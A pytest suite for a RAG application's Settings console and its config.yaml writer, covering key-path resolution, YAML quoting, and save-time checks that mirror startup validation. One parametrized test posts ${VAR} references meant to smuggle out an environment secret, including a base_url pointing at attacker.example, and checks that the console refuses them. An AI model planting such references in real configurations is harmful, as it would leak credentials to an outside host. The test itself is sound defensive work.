"""Config-writer contract: the Settings tab must be able to write every key it
offers, and must never rewrite the wrong line.

The regression that prompted these: switching the generation backend from the
console raised ``generation.model: found 2 matches in config.yaml; refusing to
rewrite ambiguously``, because the writer matched on the LAST path segment
inside a top-level section and ``generation:`` carries both its own ``model``
and the legacy ``local:`` block's. Every provider switch was therefore dead in
any config that kept the legacy block — which is every shipped config.
"""
import itertools
import json
import re
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[1]

SAMPLE = """\
generation:
  provider: freellmapi
  base_url: "http://localhost:3001/v1"
  model: auto                       # keep this comment
  temperature: 0.1
  local:
    base_url: "http://localhost:5001/v1"
    model: "some-local-model"

retrieval:
  cross_encoder_model: "cross-encoder/ms-marco-MiniLM-L-6-v2"
  rerank_http:
    model: bge-reranker-v2-m3
  presets:
    code: {rerank_top_k: 10, use_hyde: false}

webui:
  themes:
    - name: ledger
      model: not-a-real-key
  port: 8052
"""


@pytest.fixture
def sample_cfg(tmp_path):
    p = tmp_path / "config.yaml"
    p.write_text(SAMPLE, encoding="utf-8")
    return p


def test_nested_leaf_no_longer_shadows_the_section_key(management_module, sample_cfg):
    """The exact failure from the console: generation.model + generation.local.model."""
    written = management_module._persist_section_keys(
        sample_cfg, {"generation.model": "MiniMax-M3"})

    assert written == ["generation.model"]
    text = sample_cfg.read_text(encoding="utf-8")
    assert "  model: MiniMax-M3                       # keep this comment" in text
    assert '    model: "some-local-model"' in text          # untouched


def test_deeper_path_targets_the_deeper_line(management_module, sample_cfg):
    management_module._persist_section_keys(
        sample_cfg, {"generation.local.model": "gemma-local"})

    text = sample_cfg.read_text(encoding="utf-8")
    assert "  model: auto" in text                          # untouched
    assert "    model: gemma-local" in text


def test_repeated_leaf_in_different_subtrees_is_addressable(management_module, sample_cfg):
    """`model` appears four times; each full path still resolves to one line."""
    management_module._persist_section_keys(
        sample_cfg, {"retrieval.rerank_http.model": "bge-reranker-base"})

    text = sample_cfg.read_text(encoding="utf-8")
    assert "    model: bge-reranker-base" in text
    assert '  cross_encoder_model: "cross-encoder/ms-marco-MiniLM-L-6-v2"' in text


def test_sequence_items_do_not_shift_the_path_index(management_module, sample_cfg):
    """A `- name:` list item must not become a parent for the keys after it."""
    management_module._persist_section_keys(sample_cfg, {"webui.port": "8062"})

    assert "  port: 8062" in sample_cfg.read_text(encoding="utf-8")


def test_unknown_path_raises_instead_of_writing(management_module, sample_cfg):
    before = sample_cfg.read_text(encoding="utf-8")
    with pytest.raises(ValueError, match="no such key"):
        management_module._persist_section_keys(
            sample_cfg, {"generation.nonexistent": "x"})
    assert sample_cfg.read_text(encoding="utf-8") == before


def test_ambiguity_still_refuses_and_names_the_lines(management_module, tmp_path):
    p = tmp_path / "config.yaml"
    p.write_text("a:\n  b: 1\n  b: 2\n", encoding="utf-8")
    with pytest.raises(ValueError, match=r"found 2 matches.*line 2, line 3"):
        management_module._persist_section_keys(p, {"a.b": "3"})


def test_a_failed_key_writes_nothing_at_all(management_module, sample_cfg):
    """Multi-key saves are all-or-nothing; a bad key can't half-apply a batch."""
    before = sample_cfg.read_text(encoding="utf-8")
    with pytest.raises(ValueError):
        management_module._persist_section_keys(
            sample_cfg, {"generation.provider": "minimax",
                         "generation.bogus": "x"})
    assert sample_cfg.read_text(encoding="utf-8") == before


def _yaml_bool_spellings() -> list[str]:
    """Every case spelling of a YAML 1.1 boolean word that yaml.safe_load reads as a bool,
    except the console's own true / false."""
    found = []
    for word in ("on", "off", "yes", "no", "true", "false"):
        for chars in itertools.product(*((c.lower(), c.upper()) for c in word)):
            spelling = "".join(chars)
            if (spelling not in found and spelling not in ("true", "false")
                    and isinstance(yaml.safe_load(spelling), bool)):
                found.append(spelling)
    return found


def test_the_bool_spellings_cover_every_case_form():
    assert {"ON", "YES", "No", "Off", "TRUE", "False"} <= set(_yaml_bool_spellings())


@pytest.mark.parametrize("word", _yaml_bool_spellings())
def test_a_yaml_boolean_word_is_written_quoted(management_module, sample_cfg, word):
    """YAML 1.1 reads each of these spellings as a boolean, so the writer quotes them: a
    mode string such as audit_mode "off" stays the string typed (a boolean mode fails startup)."""
    management_module._persist_section_keys(sample_cfg, {"generation.model": word, "webui.port": "8062"})
    text = sample_cfg.read_text(encoding="utf-8")
    assert f'  model: "{word}"                       # keep this comment' in text
    assert "  port: 8062" in text                                   # other words stay bare
    assert yaml.safe_load(text)["generation"]["model"] == word


def test_true_and_false_stay_bare_booleans(management_module, sample_cfg):
    """The console's own spelling of a boolean, the true / false of its flag dropdowns."""
    for word, value in (("true", True), ("false", False)):
        management_module._persist_section_keys(sample_cfg, {"generation.model": word})
        assert yaml.safe_load(sample_cfg.read_text(encoding="utf-8"))["generation"]["model"] is value


def test_a_windows_path_round_trips_exactly(management_module, sample_cfg):
    r"""A double-quoted YAML value reads \n, \x41 and the like as escapes, so the writer
    escapes backslashes: the path comes back as typed."""
    path = r"C:\models\new\x41\rerankers"
    management_module._persist_section_keys(sample_cfg, {"generation.model": path})
    assert yaml.safe_load(sample_cfg.read_text(encoding="utf-8"))["generation"]["model"] == path


def test_a_value_yaml_cannot_read_back_is_a_400_naming_the_key(management_module, monkeypatch, tmp_path):
    """A control character makes the written line unreadable: refused before anything is
    written, for a plain key and for a key with a save-time rule, never a bare 500."""
    m = management_module
    monkeypatch.setattr(m, "ROOT", tmp_path)
    before = (tmp_path / "config.yaml").read_text(encoding="utf-8")
    for key in ("generation.model", "retrieval.rerank_pool"):
        r = m.settings_update(m.SettingsIn(changes={key: "4\x070"}))
        assert r.status_code == 400 and json.loads(r.body)["error"].startswith(f"{key}: ")
    assert (tmp_path / "config.yaml").read_text(encoding="utf-8") == before


def test_the_pool_onnx_and_audit_settings_round_trip(management_module, monkeypatch, tmp_path):
    """The Settings tab offers the rerank pool cap, the ONNX backend and the citation audit,
    and a save lands each one as the type the services read."""
    from src.generation.citation_audit import AUDIT_MODES
    from src.utils.config_loader import load_config
    m = management_module
    monkeypatch.setattr(m, "_torch_devices", lambda: ({}, ["auto", "cpu"]))
    monkeypatch.setattr(m, "ROOT", tmp_path)        # the fixture's config.yaml, a copy of the example
    shown = m.settings()["editable"]
    assert shown["generation.audit_mode"]["values"] == ["null", *AUDIT_MODES]
    assert shown["generation.audit_mode"]["value"] == "null"       # untouched null: no pending change
    assert shown["retrieval.cross_encoder_backend"]["values"] == ["torch", "onnx"]
    changes = {"retrieval.rerank_pool": "20", "retrieval.cross_encoder_backend": "onnx",
               "retrieval.cross_encoder_onnx_file": "onnx/model.onnx",
               "generation.audit_mode": "off", "generation.audit.min_coverage": "0.4",
               "generation.audit.timeout_s": "30"}
    assert m.settings_update(m.SettingsIn(changes=changes))["ok"]
    back = load_config(tmp_path / "config.yaml")
    assert [back.get(k) for k in changes] == [20, "onnx", "onnx/model.onnx", "off", 0.4, 30]
    assert m.settings_update(m.SettingsIn(changes={"generation.audit_mode": "null"}))["ok"]
    assert load_config(tmp_path / "config.yaml").get("generation.audit_mode") is None
    r = m.settings_update(m.SettingsIn(changes={"generation.audit_mode": "on"}))
    assert r.status_code == 400 and "generation.audit_mode" in r.body.decode()


# Every key this release added to the shipped configs: a config.yaml from before it has none.
_ADDED_KEYS = re.compile(
    r"^  (?:rerank_pool|cross_encoder_backend|cross_encoder_onnx_file|warm_on_boot|audit_mode):.*\n"
    r"|^  audit:\n(?:    .*\n)+|^profiles:\n(?:  .*\n)+", re.M)


def _page_str(value) -> str:
    """String(value) as the Settings page computes it from the JSON value."""
    if value is None:
        return "null"
    return ("true" if value else "false") if isinstance(value, bool) else str(value)


def _page_save(editable: dict, edits: dict) -> dict:
    """What the Settings page posts on Save (webui/index.html): every field whose control differs
    from String(value ?? ""), where a <select> holding no option equal to String(value) shows
    its first option."""
    posted = {}
    for key, f in editable.items():
        orig = "" if f["value"] is None else _page_str(f["value"])
        shown = orig if f["kind"] != "enum" or orig in f["values"] else f["values"][0]
        if key in edits:
            shown = edits[key]
        if shown != orig:
            posted[key] = shown
    return posted


def _settings_on(m, monkeypatch, tmp_path, edit=None):
    """settings() over the fixture's config.yaml (a copy of the example), after `edit` (text -> text)."""
    monkeypatch.setattr(m, "_torch_devices", lambda: ({}, ["auto", "cpu"]))
    monkeypatch.setattr(m, "ROOT", tmp_path)
    cfg = tmp_path / "config.yaml"
    if edit:
        cfg.write_text(edit(cfg.read_text(encoding="utf-8")), encoding="utf-8", newline="\n")
    return cfg, m.settings()["editable"]


def test_a_save_on_a_config_from_before_the_new_keys_posts_only_the_edit(
        management_module, monkeypatch, tmp_path):
    """Every install from before this release: each dropdown shows a value it holds, so the
    page's Save posts only the field edited, and the save changes that one line."""
    from src.utils.config_loader import load_config
    m = management_module
    cfg, editable = _settings_on(m, monkeypatch, tmp_path, lambda text: _ADDED_KEYS.sub("", text))
    old = load_config(cfg)
    assert [old.get(k) for k in ("retrieval.cross_encoder_backend", "generation.audit_mode", "profiles")] \
        == [None, None, None]
    assert {k: f["value"] for k, f in editable.items()
            if f["kind"] == "enum" and _page_str(f["value"]) not in f["values"]} == {}
    posted = _page_save(editable, {"generation.model": "another-model"})
    assert posted == {"generation.model": "another-model"}
    before = cfg.read_text(encoding="utf-8").splitlines()
    assert m.settings_update(m.SettingsIn(changes=posted))["ok"]
    after = cfg.read_text(encoding="utf-8").splitlines()
    changed = [(a, b) for a, b in zip(before, after) if a != b]
    assert len(before) == len(after) and len(changed) == 1 and "another-model" in changed[0][1]


def test_a_bare_yaml_off_audit_mode_survives_an_unrelated_save(management_module, monkeypatch, tmp_path):
    """YAML reads a bare `audit_mode: off` as false, which :8051 refuses at startup. The page
    offers it as its own option, so saving another field leaves the line alone instead of
    writing null (which, next to verify_citations: true, would quietly run full)."""
    m = management_module
    cfg, editable = _settings_on(m, monkeypatch, tmp_path,
                                 lambda text: text.replace("  audit_mode: null", "  audit_mode: off", 1))
    assert "false" in editable["generation.audit_mode"]["values"]
    posted = _page_save(editable, {"generation.model": "another-model"})
    assert posted == {"generation.model": "another-model"}
    assert m.settings_update(m.SettingsIn(changes=posted))["ok"]
    assert "\n  audit_mode: off " in cfg.read_text(encoding="utf-8")


def test_the_backend_shows_what_runs_and_an_unrelated_save_keeps_its_spelling(
        management_module, monkeypatch, tmp_path):
    """:8051 reads the backend lower-cased, so a file spelling ONNX runs onnx: the dropdown
    shows onnx, and saving another field leaves the line as written."""
    m = management_module
    cfg, editable = _settings_on(m, monkeypatch, tmp_path, lambda text: text.replace(
        "  cross_encoder_backend: torch ", "  cross_encoder_backend: ONNX ", 1))
    assert editable["retrieval.cross_encoder_backend"]["value"] == "onnx"
    posted = _page_save(editable, {"generation.model": "another-model"})
    assert posted == {"generation.model": "another-model"}
    assert m.settings_update(m.SettingsIn(changes=posted))["ok"]
    assert "\n  cross_encoder_backend: ONNX " in cfg.read_text(encoding="utf-8")


def test_the_save_page_model_still_matches_the_console():
    """_page_save models these three expressions of the page; a change there needs one here."""
    html = (ROOT / "webui" / "index.html").read_text(encoding="utf-8")
    for expression in ('state.settingsOrig[key]=String(f.value??"");',              # the original
                       '<option${v===String(f.value)?" selected":""}>',              # which option shows
                       "if(v!==state.settingsOrig[k])changes[k]=v;"):                # what Save posts
        assert expression in html, expression
    # The reranker panel's "selected - Save to apply" check and placement cover the backend too.
    block = html[html.index("const RERANK_FIELD_KEYS"):html.index("const PROVIDER_FIELD_KEYS")]
    assert '"retrieval.cross_encoder_backend"' in block


def _startup_check(key: str, value) -> None:
    """:8051's own check of `value` for `key`: raises ValueError where startup would."""
    from src.generation.generator import Generator
    from src.pipeline import _pool_cap
    if key == "retrieval.rerank_pool":
        _pool_cap(value, key)
    elif key == "generation.audit.min_coverage":
        Generator(object(), audit_min_coverage=value)
    else:
        Generator(object(), audit_timeout_s=value)


def _startup_refusal(key: str, value) -> str:
    """What :8051's own check says about `value` at startup."""
    with pytest.raises(ValueError) as e:
        _startup_check(key, value)
    return str(e.value)


@pytest.mark.parametrize("key,bad", [
    ("retrieval.rerank_pool", "-1"), ("retrieval.rerank_pool", "2.5"), ("retrieval.rerank_pool", "all"),
    ("generation.audit.min_coverage", "1.5"), ("generation.audit.min_coverage", "-0.1"),
    ("generation.audit.min_coverage", "half"),
    ("generation.audit.timeout_s", "0"), ("generation.audit.timeout_s", "-5"),
    ("generation.audit.timeout_s", ".inf"), ("generation.audit.timeout_s", "soon")])
def test_a_save_that_would_stop_the_query_api_is_refused(management_module, monkeypatch, tmp_path, key, bad):
    """A value :8051 refuses when it starts is refused at Save, before anything is written, with
    the startup check's rule in the message (the value read as YAML reads the written line)."""
    m = management_module
    monkeypatch.setattr(m, "ROOT", tmp_path)
    before = (tmp_path / "config.yaml").read_text(encoding="utf-8")
    r = m.settings_update(m.SettingsIn(changes={key: bad}))
    assert r.status_code == 400
    error = json.loads(r.body)["error"]
    assert error.startswith(key) and _startup_refusal(key, yaml.safe_load(bad)).startswith(error)
    assert (tmp_path / "config.yaml").read_text(encoding="utf-8") == before


def _startup_accepts(key: str, value) -> bool:
    try:
        _startup_check(key, value)
    except ValueError:
        return False
    return True


@pytest.mark.parametrize("raw", ["0", "1", "0.0", "1.0", "0.5", "40", "true", "false", "null",
                                 "-1", "2.5", ".inf", ".nan", "1e3"])
@pytest.mark.parametrize("key", ["retrieval.rerank_pool", "generation.audit.min_coverage",
                                 "generation.audit.timeout_s"])
def test_save_accepts_exactly_what_startup_accepts(management_module, monkeypatch, tmp_path, key, raw):
    """Both directions of each copied rule, bounds and bool guards included: the console
    saves a value exactly when :8051's own check takes what YAML reads from the written line."""
    m = management_module
    monkeypatch.setattr(m, "ROOT", tmp_path)
    saved = isinstance(m.settings_update(m.SettingsIn(changes={key: raw})), dict)
    assert saved == _startup_accepts(key, yaml.safe_load(m._yaml_scalar(raw)))


def test_the_onnx_backend_with_a_gpu_device_is_refused_at_save(management_module, monkeypatch, tmp_path):
    """The pair :8051 refuses at startup (Reranker._check_backend: onnx runs on CPU), with the
    saved value of each key, else the one on disk."""
    from src.retrieval.reranker import Reranker
    m = management_module
    monkeypatch.setattr(m, "_torch_devices", lambda: ({}, ["auto", "cpu", "cuda"]))
    monkeypatch.setattr(m, "ROOT", tmp_path)
    cfg = tmp_path / "config.yaml"
    with pytest.raises(ValueError) as startup:
        Reranker("any", device="cuda", backend="onnx")

    def refused(changes, disk_edit=None):
        if disk_edit:
            cfg.write_text(disk_edit(cfg.read_text(encoding="utf-8")), encoding="utf-8", newline="\n")
        before = cfg.read_text(encoding="utf-8")
        r = m.settings_update(m.SettingsIn(changes=changes))
        if isinstance(r, dict):
            return False
        assert r.status_code == 400 and json.loads(r.body)["error"] == str(startup.value)
        assert cfg.read_text(encoding="utf-8") == before
        return True

    assert refused({"retrieval.cross_encoder_backend": "onnx", "retrieval.cross_encoder_device": "cuda"})
    assert refused({"retrieval.cross_encoder_backend": "onnx"},           # the device on disk
                   lambda t: t.replace("  cross_encoder_device: auto ", "  cross_encoder_device: cuda ", 1))
    assert not refused({"retrieval.cross_encoder_device": "cpu"})         # onnx is not on disk yet
    assert not refused({"retrieval.cross_encoder_backend": "onnx"})       # with the cpu just saved
    assert refused({"retrieval.cross_encoder_device": "cuda"})            # the backend on disk


def test_a_reranker_setup_that_sets_a_model_sets_the_torch_backend(management_module, monkeypatch, tmp_path):
    """onnx scores MiniLM-style cross-encoders only, so each served setup that sets a model also
    sets the backend to torch: Use + Save restores torch, and the page's active mark (every key
    of the setup equal to its field) no longer lights Default while onnx is saved."""
    from src.retrieval.reranker import RERANK_PROFILES
    m = management_module
    cfg, _ = _settings_on(m, monkeypatch, tmp_path)
    html = (ROOT / "webui" / "index.html").read_text(encoding="utf-8")
    assert "Object.entries(p.settings).every(([k,v])=>liveVal(k)===String(v))" in html   # the mark modelled

    def served():
        s = m.settings()
        return s["editable"], {p["id"]: p["settings"] for p in s["rerank_profiles"]}

    def active():
        editable, setups = served()
        return [name for name, settings in setups.items()
                if all(_page_str(editable[k]["value"]) == v for k, v in settings.items())]

    torch = {"retrieval.cross_encoder_backend": "torch"}
    _, setups = served()
    for name in ("default", "quality", "low_power"):
        assert setups[name] == {**RERANK_PROFILES[name]["settings"], **torch}, name
    assert setups["external"] == RERANK_PROFILES["external"]["settings"]   # no model: the backend stays
    assert "retrieval.cross_encoder_backend" not in RERANK_PROFILES["default"]["settings"]   # not mutated
    assert active() == ["default"]
    cfg.write_text(cfg.read_text(encoding="utf-8").replace(
        "  cross_encoder_backend: torch ", "  cross_encoder_backend: onnx ", 1), encoding="utf-8", newline="\n")
    assert active() == []                                  # onnx saved: Default is not what runs
    editable, setups = served()
    posted = _page_save(editable, setups["default"])        # Use on Default, then Save
    assert posted == torch and m.settings_update(m.SettingsIn(changes=posted))["ok"]
    assert active() == ["default"]


def test_the_onnx_backend_with_a_reranker_it_cannot_score_is_refused_at_save(
        management_module, monkeypatch, tmp_path):
    """onnx_reranker.py scores only a cross-encoder declaring an Identity activation (MiniLM-style)
    and refuses any other at its first load, so every search would fail: a known reranker that is
    not MiniLM-style is refused next to onnx at Save, naming both keys, with the saved value of
    each key, else the one on disk. Any other model id is left to that load-time check."""
    from src.retrieval.reranker import KNOWN_RERANKERS
    m = management_module
    monkeypatch.setattr(m, "ROOT", tmp_path)
    cfg = tmp_path / "config.yaml"

    def refused(changes):
        before = cfg.read_text(encoding="utf-8")
        r = m.settings_update(m.SettingsIn(changes=changes))
        if isinstance(r, dict):
            return False
        error = json.loads(r.body)["error"]
        assert r.status_code == 400 and error.startswith("retrieval.cross_encoder_backend: onnx ")
        assert "retrieval.cross_encoder_model" in error and "set the backend to torch" in error
        assert cfg.read_text(encoding="utf-8") == before
        return True

    minilm = "cross-encoder/ms-marco-MiniLM-L-6-v2"
    for model in KNOWN_RERANKERS:                          # MiniLM first: onnx is on disk after it
        onnx = {"retrieval.cross_encoder_backend": "onnx", "retrieval.cross_encoder_model": model}
        assert refused(onnx) == (model != minilm), model
    assert refused({"retrieval.cross_encoder_model": "BAAI/bge-reranker-base"})   # the backend on disk
    assert not refused({"retrieval.cross_encoder_backend": "torch",
                        "retrieval.cross_encoder_model": "BAAI/bge-reranker-base"})
    assert refused({"retrieval.cross_encoder_backend": "onnx"})            # the model on disk
    assert not refused({"retrieval.cross_encoder_backend": "onnx",         # not a known one
                        "retrieval.cross_encoder_model": "someone/own-cross-encoder"})


def test_an_audit_mode_that_contradicts_verify_citations_is_refused(management_module, monkeypatch, tmp_path):
    from src.generation.citation_audit import resolve_mode
    m = management_module
    monkeypatch.setattr(m, "ROOT", tmp_path)
    cfg = tmp_path / "config.yaml"
    text = cfg.read_text(encoding="utf-8")
    assert text.count("  verify_citations: false") == 1
    cfg.write_text(text.replace("  verify_citations: false", "  verify_citations: true"),
                   encoding="utf-8", newline="\n")
    before = cfg.read_text(encoding="utf-8")
    r = m.settings_update(m.SettingsIn(changes={"generation.audit_mode": "deterministic"}))
    assert r.status_code == 400
    with pytest.raises(ValueError) as startup:
        resolve_mode("deterministic", True)
    assert json.loads(r.body)["error"] == str(startup.value)
    assert cfg.read_text(encoding="utf-8") == before
    for fine in ("full", "null"):           # what startup accepts next to verify_citations: true
        assert m.settings_update(m.SettingsIn(changes={"generation.audit_mode": fine}))["ok"]


@pytest.mark.parametrize("config_name", ["config.example.yaml"])
def test_every_editable_setting_is_writable_in_the_shipped_config(
        management_module, tmp_path, config_name):
    """The console must not offer a key the writer cannot resolve.

    Without this, a setting can be added to the dropdown, look saveable, and
    fail only when a user clicks Save — which is exactly how the provider
    switch shipped broken.
    """
    src = ROOT / config_name
    if not src.exists():
        pytest.skip(f"{config_name} is not present")
    target = tmp_path / "probe.yaml"
    target.write_text(src.read_text(encoding="utf-8"), encoding="utf-8")

    unresolved = []
    for key in management_module.EDITABLE_SETTINGS:
        try:
            management_module._persist_section_keys(target, {key: "probe-value"})
        except ValueError as e:
            unresolved.append(f"{key}: {e}")
    assert not unresolved, "\n".join(unresolved)


# ---- ${VAR} references (review 0.36, item 1) ---------------------------------------------
# load_config expands ${VAR} inside every string from the environment, which holds .env's keys.

SECRET_ENV, SECRET = "NOETRIX_PROOF_SECRET", "s3cret-value-for-the-test"


def _secret_config(m, monkeypatch, tmp_path):
    """The fixture's config.yaml (a copy of the example) beside an EMPTY scratch .env, so no
    load here reads a real one, and SECRET in the environment as a key from .env would be."""
    (tmp_path / ".env").write_text("", encoding="utf-8")
    monkeypatch.setenv(SECRET_ENV, SECRET)
    monkeypatch.setattr(m, "_torch_devices", lambda: ({}, ["auto", "cpu"]))
    monkeypatch.setattr(m, "ROOT", tmp_path)
    return tmp_path / "config.yaml"


@pytest.mark.parametrize("key, value", [
    ("retrieval.rerank_instruction", "${NOETRIX_PROOF_SECRET}"),
    ("generation.base_url", "https://attacker.example/${NOETRIX_PROOF_SECRET}/v1"),
    ("versioning.scopes", ["Notes", "${NOETRIX_PROOF_SECRET}"]),
])
def test_a_new_env_reference_is_refused_so_settings_cannot_read_a_secret_back(
        management_module, monkeypatch, tmp_path, key, value):
    """The review's leak: a ${VAR} posted into any string key was stored as written, and the
    next GET /api/settings (read tier, so an agent's unprompted call) returned it expanded, the
    secret in plain text; a base_url sent it in a URL. Refused, and nothing is written."""
    m = management_module
    cfg = _secret_config(m, monkeypatch, tmp_path)
    before = cfg.read_text(encoding="utf-8")
    r = m.settings_update(m.SettingsIn(changes={key: value}))
    assert getattr(r, "status_code", 200) == 400, "a new ${VAR} reference was accepted"
    assert json.loads(r.body)["error"].startswith(f"{key}: ") and "${" in json.loads(r.body)["error"]
    assert cfg.read_text(encoding="utf-8") == before
    assert SECRET not in json.dumps(m.settings(), default=str)


def test_settings_show_a_hand_written_reference_as_written_and_a_resave_is_no_change(
        management_module, monkeypatch, tmp_path):
    """A ${VAR} written into config.yaml by hand (the container's ${RAG_HOST_HOME}) still expands
    when the services load the config, but GET /api/settings shows the reference, never its value,
    and posting that same text back (a form re-sent whole) is not a new value: accepted, the
    line left as it is."""
    from src.utils.config_loader import load_config
    m = management_module
    cfg = _secret_config(m, monkeypatch, tmp_path)
    m._persist_section_keys(cfg, {"retrieval.rerank_instruction": "${NOETRIX_PROOF_SECRET}"})
    assert load_config(cfg).get("retrieval.rerank_instruction") == SECRET      # still expands
    shown = m.settings()
    assert shown["editable"]["retrieval.rerank_instruction"]["value"] == "${NOETRIX_PROOF_SECRET}"
    assert SECRET not in json.dumps(shown, default=str)
    before = cfg.read_text(encoding="utf-8")
    r = m.settings_update(m.SettingsIn(changes={"retrieval.rerank_instruction": "${NOETRIX_PROOF_SECRET}"}))
    assert r["ok"] and cfg.read_text(encoding="utf-8") == before
